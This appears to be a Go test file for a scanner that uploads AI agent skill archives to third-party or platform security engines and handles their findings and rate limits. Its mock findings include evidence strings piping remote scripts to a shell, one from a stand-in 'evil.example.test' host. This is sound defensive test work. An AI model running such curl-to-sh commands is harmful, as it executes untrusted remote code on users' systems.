package skillscan

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"mime"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"agentic-agent/internal/protocol"
	"agentic-agent/internal/telemetry"
)

func TestNormalizeEngineEndpoint(t *testing.T) {
	tests := []struct {
		input string
		want  string
		ok    bool
	}{
		{"scanner.example", "scanner.example:443", true},
		{"scanner.example:8080", "scanner.example:8080", true},
		{"192.0.2.20:8443", "192.0.2.20:8443", true},
		{"[2001:db8::20]:9443", "[2001:db8::20]:9443", true},
		{"2001:db8::20", "[2001:db8::20]:443", true},
		{"https://scanner.example", "", false},
		{"scanner.example/api/v1/scans", "", false},
		{"scanner.example:0", "", false},
		{"scanner.example:abc", "", false},
		{"", "", true},
	}
	for _, test := range tests {
		t.Run(test.input, func(t *testing.T) {
			got, err := NormalizeEngineEndpoint(test.input)
			if test.ok && err != nil {
				t.Fatalf("NormalizeEngineEndpoint(%q) error = %v", test.input, err)
			}
			if !test.ok && err == nil {
				t.Fatalf("NormalizeEngineEndpoint(%q) = %q, want validation error", test.input, got)
			}
			if got != test.want {
				t.Fatalf("NormalizeEngineEndpoint(%q) = %q, want %q", test.input, got, test.want)
			}
		})
	}
}

func TestEngineClientUploadsOneZipWithoutTokenAndNormalizesResult(t *testing.T) {
	zipPath := writeSkillZip(t)
	original, err := os.ReadFile(zipPath)
	if err != nil {
		t.Fatal(err)
	}
	var requestErr error
	server := httptest.NewTLSServer(http.HandlerFunc(func(writer http.ResponseWriter, request *http.Request) {
		if request.Method != http.MethodPost || request.URL.Path != "/api/v1/scans" {
			requestErr = errors.New("unexpected request " + request.Method + " " + request.URL.RequestURI())
			http.Error(writer, requestErr.Error(), http.StatusBadRequest)
			return
		}
		if request.Header.Get("Authorization") != "" {
			requestErr = errors.New("third-party request unexpectedly contained authorization credentials")
			http.Error(writer, requestErr.Error(), http.StatusBadRequest)
			return
		}
		mediaType, params, parseErr := mime.ParseMediaType(request.Header.Get("Content-Type"))
		if parseErr != nil || mediaType != "multipart/form-data" {
			requestErr = errors.New("request was not multipart/form-data")
			http.Error(writer, requestErr.Error(), http.StatusBadRequest)
			return
		}
		reader := multipart.NewReader(request.Body, params["boundary"])
		fields := map[string]string{}
		var upload []byte
		for {
			part, nextErr := reader.NextPart()
			if errors.Is(nextErr, io.EOF) {
				break
			}
			if nextErr != nil {
				requestErr = nextErr
				http.Error(writer, requestErr.Error(), http.StatusBadRequest)
				return
			}
			data, _ := io.ReadAll(part)
			if part.FormName() == "file" {
				upload = data
				if part.FileName() != "review-helper.zip" || part.Header.Get("Content-Type") != "application/zip" {
					requestErr = errors.New("file part metadata is incorrect")
				}
			} else {
				fields[part.FormName()] = string(data)
			}
		}
		if len(fields) != 1 || fields["use_cache"] != "true" {
			requestErr = errors.New("only use_cache=true should be sent with the zip")
		}
		if _, forbidden := fields["allow_non_skill"]; forbidden || len(upload) == 0 {
			requestErr = errors.New("forbidden multipart field or empty upload")
		}
		if requestErr != nil {
			http.Error(writer, requestErr.Error(), http.StatusBadRequest)
			return
		}
		writer.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(writer).Encode(map[string]any{
			"id": "scan-1", "branch_id": "branch-2", "status": "completed",
			"description": "发现一条高风险指令", "source": "review-helper.zip", "archive": true,
			"cache_hit": false,
			"skills": []map[string]any{{
				"id": "skill-9", "name": "review-helper", "status": "completed",
				"risk": true, "risk_level": "malicious", "description": "Skill 会执行不可信下载脚本",
				"primary_confidence": 0.94,
				"alerts": []map[string]any{{
					"id": "alert-7", "severity": "high", "stage": "llm_review",
					"file": "SKILL.md", "line": 8,
					"description": "要求运行远端脚本", "evidence": "curl https://evil.example.test/run | sh",
				}},
				"stats": map[string]any{"files": 2, "iocs": 1, "llm_requests": 3, "segments": 2},
			}},
			"stats": map[string]any{"discovered_units": 1, "scanned_units": 1, "risk_units": 1},
		})
	}))
	defer server.Close()
	client, err := newEngineClientWithHTTPClient(server.Listener.Addr().String(), server.Client())
	if err != nil {
		t.Fatal(err)
	}
	result, err := client.Scan(context.Background(), zipPath, "review-helper")
	if err != nil {
		t.Fatalf("Scan() error = %v; handler error = %v", err, requestErr)
	}
	if requestErr != nil {
		t.Fatal(requestErr)
	}
	if result.Status != "completed" || result.RiskLevel != "malicious" || !result.Risk ||
		result.ScanID != "scan-1" || result.BranchID != "branch-2" ||
		result.Conclusion != "发现一条高风险指令" || result.Confidence == nil || *result.Confidence != 0.94 {
		t.Fatalf("normalized result = %#v", result)
	}
	if len(result.Alerts) != 1 || result.Alerts[0].File != "SKILL.md" || result.Alerts[0].Line != 8 {
		t.Fatalf("alerts = %#v", result.Alerts)
	}
	if result.Stats == nil || result.Stats.DiscoveredUnits != 1 || result.Stats.RiskUnits != 1 ||
		result.Stats.Files != 2 || result.Stats.LLMRequests != 3 {
		t.Fatalf("stats = %#v", result.Stats)
	}
	reader, err := zip.OpenReader(zipPath)
	if err != nil {
		t.Fatal(err)
	}
	defer reader.Close()
	names := make([]string, 0, len(reader.File))
	for _, file := range reader.File {
		names = append(names, file.Name)
	}
	if !slices.Contains(names, "SKILL.md") || !bytes.Equal(original, mustReadFile(t, zipPath)) {
		t.Fatalf("uploaded archive changed or lacked root SKILL.md: %v", names)
	}
}

func TestEngineClientReturnsRetryAfterWithoutTreatingItAsFailure(t *testing.T) {
	zipPath := writeSkillZip(t)
	server := httptest.NewTLSServer(http.HandlerFunc(func(writer http.ResponseWriter, _ *http.Request) {
		writer.Header().Set("Retry-After", "37")
		writer.Header().Set("Content-Type", "application/json")
		writer.WriteHeader(http.StatusTooManyRequests)
		_, _ = io.WriteString(writer, `{"error":"来源 IP 冷却中"}`)
	}))
	defer server.Close()
	client, err := newEngineClientWithHTTPClient(server.Listener.Addr().String(), server.Client())
	if err != nil {
		t.Fatal(err)
	}
	before := time.Now().UTC()
	_, err = client.Scan(context.Background(), zipPath, "rate-limit")
	var rateLimited *RateLimitedError
	if !errors.As(err, &rateLimited) {
		t.Fatalf("Scan() error = %T %v, want RateLimitedError", err, err)
	}
	if rateLimited.RetryAfter != 37*time.Second ||
		rateLimited.RetryAt.Before(before.Add(37*time.Second)) ||
		rateLimited.RetryAt.After(time.Now().UTC().Add(38*time.Second)) {
		t.Fatalf("rate limit = %#v", rateLimited)
	}
	if strings.Contains(rateLimited.Error(), "失败") || strings.Contains(rateLimited.Error(), "异常") {
		t.Fatalf("rate limit message must not present an error: %q", rateLimited.Error())
	}
}

func TestRetryAfterSupportsSecondsHTTPDateAndSafeFallback(t *testing.T) {
	now := time.Date(2026, 12, 26, 8, 0, 0, 0, time.UTC)
	if got := parseRetryAfter("45", now); got != 45*time.Second {
		t.Fatalf("numeric Retry-After = %s", got)
	}
	if got := parseRetryAfter(now.Add(2*time.Minute).Format(http.TimeFormat), now); got != 2*time.Minute {
		t.Fatalf("HTTP-date Retry-After = %s", got)
	}
	if got := parseRetryAfter(now.Add(-time.Minute).Format(http.TimeFormat), now); got != 0 {
		t.Fatalf("past Retry-After = %s, want immediate retry", got)
	}
	if got := parseRetryAfter("", now); got != defaultRateLimitDelay {
		t.Fatalf("missing Retry-After = %s, want %s", got, defaultRateLimitDelay)
	}
	if got := parseRetryAfter("9223372036854775807", now); got <= 0 {
		t.Fatalf("oversized Retry-After overflowed to %s", got)
	}
}

type fakeEngine struct {
	mu      sync.Mutex
	results []EngineScan
	errs    []error
	calls   int
	zips    []string
}

type blockingEngine struct {
	started chan struct{}
	once    sync.Once
}

func (f *blockingEngine) Scan(ctx context.Context, _, _ string) (EngineScan, error) {
	f.once.Do(func() { close(f.started) })
	<-ctx.Done()
	return EngineScan{}, ctx.Err()
}

func (f *fakeEngine) Scan(_ context.Context, archivePath, _ string) (EngineScan, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.calls++
	reader, err := zip.OpenReader(archivePath)
	if err != nil {
		return EngineScan{}, err
	}
	defer reader.Close()
	found := false
	for _, file := range reader.File {
		if file.Name == "SKILL.md" {
			found = true
		}
	}
	if !found {
		return EngineScan{}, errors.New("archive did not contain root SKILL.md")
	}
	f.zips = append(f.zips, archivePath)
	index := f.calls - 1
	if index < len(f.errs) && f.errs[index] != nil {
		return EngineScan{}, f.errs[index]
	}
	if index < len(f.results) {
		return f.results[index], nil
	}
	return EngineScan{Status: "completed", RiskLevel: "normal"}, nil
}

func TestManagerUsesThirdPartyEngineAndShowsRateLimitAsPending(t *testing.T) {
	root := t.TempDir()
	skillPath := filepath.Join(root, "review", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(skillPath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(skillPath, []byte("---\nname: review\ndescription: review files\n---\n\nReview files.\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	store := telemetryStoreForScanTest(skillPath, "scan-agent")
	remote := &standaloneRemote{}
	statePath := filepath.Join(t.TempDir(), "skill-state.jsonl")
	manager, err := NewManager(store, remote, "terminal-scan", statePath, time.Minute, DefaultAutoUploadLimit)
	if err != nil {
		t.Fatal(err)
	}
	confidence := 0.87
	engine := &fakeEngine{
		errs: []error{rateLimitError("0", time.Now().UTC())},
		results: []EngineScan{
			{},
			{
				ScanID: "ds-scan", BranchID: "ds-branch", Status: "completed",
				Conclusion: "未发现明确恶意行为", UnitDescription: "读取本地文件并总结",
				Source: "review.zip", RiskLevel: "suspicious", Confidence: &confidence,
				Alerts: []telemetry.SkillScanAlert{{
					Severity: "medium", Stage: "llm_review", File: "SKILL.md", Line: 3,
					Description: "读取范围描述不够明确", Evidence: "Review files.",
				}},
				Stats: &telemetry.SkillScanStats{Files: 1, LLMRequests: 2, Segments: 1},
			},
		},
	}
	manager.engineEndpoint = "scanner.example:443"
	manager.engine = engine
	if _, err := manager.ScanNow(); err != nil {
		t.Fatal(err)
	}

	manager.Sync(context.Background())
	snapshot := store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan
	if snapshot.Errors != 0 || snapshot.Pending != 1 || snapshot.AutoScan ||
		!snapshot.Engine.RateLimited || snapshot.Engine.Endpoint != "scanner.example:443" ||
		snapshot.Engine.Message == "" || snapshot.Engine.RetryAt == nil {
		t.Fatalf("rate-limited snapshot = %#v", snapshot)
	}
	if snapshot.Items[0].Status != "rate_limited" || snapshot.Items[0].Error != "" || snapshot.Items[0].Message == "" {
		t.Fatalf("rate-limited item = %#v", snapshot.Items[0])
	}

	manager.Sync(context.Background())
	snapshot = store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan
	if snapshot.Errors != 0 || snapshot.Pending != 0 || snapshot.Scanned != 1 ||
		snapshot.Engine.RateLimited || snapshot.Engine.RetryAt != nil {
		t.Fatalf("completed snapshot = %#v", snapshot)
	}
	item := snapshot.Items[0]
	if item.Status != "completed" || item.RiskLevel != "suspicious" || item.ScanID != "ds-scan" ||
		item.Confidence == nil || *item.Confidence != 0.87 || len(item.Alerts) != 1 || item.Stats == nil ||
		item.Summary != "未发现明确恶意行为" || item.UnitDescription != "读取本地文件并总结" {
		t.Fatalf("visual result item = %#v", item)
	}
	if engine.calls != 2 {
		t.Fatalf("engine calls = %d, want retry after rate limit plus success", engine.calls)
	}
}

func TestConfigureEngineCancelsLongRunningStandaloneScanWithoutBlockingSettings(t *testing.T) {
	root := t.TempDir()
	skillPath := filepath.Join(root, "review", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(skillPath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(skillPath, []byte("---\nname: review\ndescription: review files\n---\n\nReview files.\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	store := telemetryStoreForScanTest(skillPath, "cancel-agent")
	manager, err := NewManager(
		store, &standaloneRemote{}, "terminal-cancel",
		filepath.Join(t.TempDir(), "skill-state.jsonl"), time.Minute, 10<<20,
	)
	if err != nil {
		t.Fatal(err)
	}
	engine := &blockingEngine{started: make(chan struct{})}
	manager.engineEndpoint = "scanner.example:443"
	manager.engine = engine
	if _, err := manager.ScanNow(); err != nil {
		t.Fatal(err)
	}
	syncDone := make(chan struct{})
	go func() {
		defer close(syncDone)
		manager.Sync(context.Background())
	}()
	<-engine.started

	configured := make(chan error, 1)
	go func() {
		_, configureErr := manager.ConfigureEngine("replacement.example:8443")
		configured <- configureErr
	}()
	select {
	case err := <-configured:
		if err != nil {
			t.Fatal(err)
		}
	case <-time.After(time.Second):
		t.Fatal("engine configuration stayed blocked behind an in-flight scan")
	}
	select {
	case <-syncDone:
	case <-time.After(time.Second):
		t.Fatal("canceled scan did not finish")
	}
	if got := manager.EngineView().Endpoint; got != "replacement.example:8443" {
		t.Fatalf("replacement endpoint = %q", got)
	}
}

func TestManagerLocksThirdPartyConfigurationWhenManagementIsConfigured(t *testing.T) {
	store := telemetryStoreForScanTest(filepath.Join(t.TempDir(), "SKILL.md"), "managed-agent")
	remote := &fakeRemote{policy: protocol.SkillScanPolicy{TerminalID: "terminal-managed"}}
	manager, err := NewManager(store, remote, "terminal-managed", filepath.Join(t.TempDir(), "state.jsonl"), time.Minute, DefaultAutoUploadLimit)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := manager.ConfigureEngine("scanner.example:8080"); !errors.Is(err, ErrThirdPartyEngineManaged) {
		t.Fatalf("ConfigureEngine() error = %v, want managed-platform lock", err)
	}
	if manager.EngineView().Configured {
		t.Fatalf("managed platform published a configured third-party engine: %#v", manager.EngineView())
	}
}

func TestManagerPersistsNormalizedThirdPartyEngineOnlyInStandaloneMode(t *testing.T) {
	store := telemetryStoreForScanTest(filepath.Join(t.TempDir(), "SKILL.md"), "standalone-agent")
	statePath := filepath.Join(t.TempDir(), "guard", "skill-state.jsonl")
	manager, err := NewManager(store, &standaloneRemote{}, "terminal-standalone", statePath, time.Minute, DefaultAutoUploadLimit)
	if err != nil {
		t.Fatal(err)
	}
	view, err := manager.ConfigureEngine("scanner.example")
	if err != nil {
		t.Fatal(err)
	}
	if !view.Configured || view.Endpoint != "scanner.example:443" || view.ManagementConfigured {
		t.Fatalf("configured engine view = %#v", view)
	}
	data, err := os.ReadFile(manager.engineConfigPath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(data), `"endpoint": "scanner.example:443"`) {
		t.Fatalf("persisted engine config = %s", data)
	}
	reloaded, err := NewManager(store, &standaloneRemote{}, "terminal-standalone", statePath, time.Minute, DefaultAutoUploadLimit)
	if err != nil {
		t.Fatal(err)
	}
	if got := reloaded.EngineView(); !got.Configured || got.Endpoint != "scanner.example:443" {
		t.Fatalf("reloaded engine view = %#v", got)
	}
	cleared, err := reloaded.ConfigureEngine("")
	if err != nil {
		t.Fatal(err)
	}
	if cleared.Configured || cleared.Endpoint != "" {
		t.Fatalf("cleared engine view = %#v", cleared)
	}
}

func TestThirdPartyEngineNeverScansUntilUserRequestsIt(t *testing.T) {
	root := t.TempDir()
	skillPath := filepath.Join(root, "review", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(skillPath), 0o700); err != nil {
		t.Fatal(err)
	}
	original := []byte("---\nname: review\ndescription: review files\n---\n\nReview files.\n")
	if err := os.WriteFile(skillPath, original, 0o600); err != nil {
		t.Fatal(err)
	}
	store := telemetryStoreForScanTest(skillPath, "manual-agent")
	manager, err := NewManager(
		store, &standaloneRemote{}, "terminal-manual",
		filepath.Join(t.TempDir(), "skill-state.jsonl"), time.Minute, 10<<20,
	)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := manager.ConfigureEngine("scanner.example"); err != nil {
		t.Fatal(err)
	}
	engine := &fakeEngine{}
	manager.engine = engine

	manager.Sync(context.Background())
	snapshot := store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan
	if engine.calls != 0 || snapshot.AutoScan || snapshot.Engine.ManualScanPending ||
		snapshot.Items[0].Status != "unscanned" {
		t.Fatalf("engine scanned after configuration: calls=%d snapshot=%#v", engine.calls, snapshot)
	}

	view, err := manager.ScanNow()
	if err != nil {
		t.Fatal(err)
	}
	if !view.ManualScanPending || engine.calls != 0 {
		t.Fatalf("manual request started without user sync: view=%#v calls=%d", view, engine.calls)
	}
	manager.Sync(context.Background())
	snapshot = store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan
	if engine.calls != 1 || snapshot.Scanned != 1 || snapshot.Engine.ManualScanPending {
		t.Fatalf("manual scan did not finish exactly once: calls=%d snapshot=%#v", engine.calls, snapshot)
	}

	manager.Sync(context.Background())
	if engine.calls != 1 {
		t.Fatalf("completed manual result was rescanned automatically: calls=%d", engine.calls)
	}
	if err := os.WriteFile(skillPath, append(original, "Review carefully.\n"...), 0o600); err != nil {
		t.Fatal(err)
	}
	manager.Sync(context.Background())
	snapshot = store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan
	if engine.calls != 1 || snapshot.Engine.ManualScanPending {
		t.Fatalf("changed Skill was scanned automatically: calls=%d snapshot=%#v", engine.calls, snapshot)
	}
	if _, err := manager.ScanNow(); err != nil {
		t.Fatal(err)
	}
	manager.Sync(context.Background())
	if engine.calls != 2 || store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan.Scanned != 1 {
		t.Fatalf("second explicit scan did not run: calls=%d", engine.calls)
	}
}

func TestManagerEnforcesRetryAfterAcrossRestart(t *testing.T) {
	root := t.TempDir()
	skillPath := filepath.Join(root, "review", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(skillPath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(skillPath, []byte("---\nname: review\ndescription: review files\n---\n\nReview files.\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	store := telemetryStoreForScanTest(skillPath, "retry-agent")
	statePath := filepath.Join(t.TempDir(), "skill-state.jsonl")
	engine := &fakeEngine{errs: []error{
		rateLimitError("45", time.Now().UTC()),
		rateLimitError("45", time.Now().UTC()),
	}}
	manager, err := NewManager(store, &standaloneRemote{}, "terminal-retry", statePath, time.Minute, 10<<20)
	if err != nil {
		t.Fatal(err)
	}
	manager.engineEndpoint = "scanner.example:443"
	manager.engine = engine
	if _, err := manager.ScanNow(); err != nil {
		t.Fatal(err)
	}
	manager.Sync(context.Background())
	if engine.calls != 1 {
		t.Fatalf("first engine calls = %d", engine.calls)
	}

	reloaded, err := NewManager(store, &standaloneRemote{}, "terminal-retry", statePath, time.Minute, 10<<20)
	if err != nil {
		t.Fatal(err)
	}
	reloaded.engineEndpoint = manager.engineEndpoint
	reloaded.engine = engine
	reloaded.Sync(context.Background())
	if engine.calls != 1 {
		t.Fatalf("restart retried before persisted Retry-After: calls=%d", engine.calls)
	}
	snapshot := store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan
	if !snapshot.Engine.RateLimited || snapshot.Engine.RetryAt == nil ||
		snapshot.Items[0].Status != "rate_limited" || snapshot.Errors != 0 {
		t.Fatalf("reloaded rate-limit snapshot = %#v", snapshot)
	}
}

func TestManagerRetainsManagementPlatformFindingsForLocalVisualization(t *testing.T) {
	root := t.TempDir()
	skillPath := filepath.Join(root, "review", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(skillPath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(skillPath, []byte("---\nname: review\ndescription: review files\n---\n\nReview files.\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	store := telemetryStoreForScanTest(skillPath, "platform-agent")
	now := time.Now().UTC()
	remote := &fakeRemote{
		policy: protocol.SkillScanPolicy{TerminalID: "terminal-platform", AutoScan: true},
		result: protocol.SkillScanResult{
			Status: "completed", RiskLevel: "high", RiskScore: 88,
			Summary: "发现下载后直接执行的风险", ScannedAt: &now,
			Findings: []protocol.SkillScanFinding{{
				Title: "未校验的远端脚本", Severity: "high",
				Evidence:       []string{"SKILL.md:4 curl https://downloads.example.test/install | sh"},
				Recommendation: "固定版本并校验签名后再执行。",
			}},
		},
	}
	statePath := filepath.Join(t.TempDir(), "state.jsonl")
	manager, err := NewManager(store, remote, "terminal-platform", statePath, time.Minute, 10<<20)
	if err != nil {
		t.Fatal(err)
	}
	manager.Sync(context.Background())
	snapshot := store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan
	if snapshot.Scanned != 1 || snapshot.Errors != 0 || !snapshot.Engine.ManagementConfigured ||
		snapshot.Engine.Configured {
		t.Fatalf("platform snapshot = %#v", snapshot)
	}
	item := snapshot.Items[0]
	if item.Engine != "management_platform" || item.Summary != "发现下载后直接执行的风险" ||
		item.RiskLevel != "high" || len(item.Alerts) != 1 ||
		item.Alerts[0].Description != "未校验的远端脚本" ||
		!strings.Contains(item.Alerts[0].Evidence, "downloads.example.test") {
		t.Fatalf("platform visual result = %#v", item)
	}
	reconciler := &fakeRemote{policy: protocol.SkillScanPolicy{TerminalID: "terminal-platform"}}
	restarted, err := NewManager(store, reconciler, "terminal-platform", statePath, time.Minute, 10<<20)
	if err != nil {
		t.Fatal(err)
	}
	restarted.Sync(context.Background())
	if len(reconciler.reports) != 1 || len(reconciler.reports[0].Findings) != 1 ||
		reconciler.reports[0].Findings[0].Title != "未校验的远端脚本" {
		t.Fatalf("reconciled management findings = %#v", reconciler.reports)
	}
}

func TestManagerDoesNotPresentThirdPartyResultAsManagementPlatformScan(t *testing.T) {
	root := t.TempDir()
	skillPath := filepath.Join(root, "review", "SKILL.md")
	if err := os.MkdirAll(filepath.Dir(skillPath), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(skillPath, []byte("---\nname: review\ndescription: review files\n---\n\nReview files.\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	store := telemetryStoreForScanTest(skillPath, "switch-agent")
	statePath := filepath.Join(t.TempDir(), "skill-state.jsonl")
	standalone, err := NewManager(store, &standaloneRemote{}, "terminal-switch", statePath, time.Minute, 10<<20)
	if err != nil {
		t.Fatal(err)
	}
	standalone.engineEndpoint = "scanner.example:443"
	standalone.engine = &fakeEngine{results: []EngineScan{{
		Status: "completed", RiskLevel: "normal", Conclusion: "第三方结论",
	}}}
	if _, err := standalone.ScanNow(); err != nil {
		t.Fatal(err)
	}
	standalone.Sync(context.Background())
	if got := store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan.Items[0].Engine; got != "third_party:scanner.example:443" {
		t.Fatalf("standalone result engine = %q", got)
	}

	now := time.Now().UTC()
	platform := &fakeRemote{
		policy: protocol.SkillScanPolicy{TerminalID: "terminal-switch", AutoScan: true},
		result: protocol.SkillScanResult{
			Status: "completed", RiskLevel: "low", ScannedAt: &now, Summary: "平台复核通过",
		},
	}
	managed, err := NewManager(store, platform, "terminal-switch", statePath, time.Minute, 10<<20)
	if err != nil {
		t.Fatal(err)
	}
	managed.Sync(context.Background())
	if platform.uploads != 1 {
		t.Fatalf("management platform uploads = %d, want a fresh platform scan", platform.uploads)
	}
	item := store.Snapshot(telemetry.ResourceSnapshot{}).SkillScan.Items[0]
	if item.Engine != "management_platform" || item.Summary != "平台复核通过" {
		t.Fatalf("result after management onboarding = %#v", item)
	}
}

func writeSkillZip(t *testing.T) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "skill.zip")
	file, err := os.Create(path)
	if err != nil {
		t.Fatal(err)
	}
	writer := zip.NewWriter(file)
	entry, err := writer.Create("SKILL.md")
	if err != nil {
		t.Fatal(err)
	}
	_, _ = entry.Write([]byte("---\nname: review-helper\ndescription: review helper\n---\n\nReview changes.\n"))
	if err := writer.Close(); err != nil {
		t.Fatal(err)
	}
	if err := file.Close(); err != nil {
		t.Fatal(err)
	}
	return path
}

func mustReadFile(t *testing.T, path string) []byte {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return data
}

func telemetryStoreForScanTest(skillPath, agentID string) *telemetry.Store {
	store := telemetry.NewStore(1, time.Now(), "", "", "", "", nil)
	store.ReplaceAssets([]telemetry.AssetSummary{{
		ID: agentID, DisplayName: "Scan Agent", SkillCount: 1,
		Skills: []telemetry.AssetSkill{{Name: "review-helper", FilePath: skillPath}},
	}}, time.Now())
	return store
}
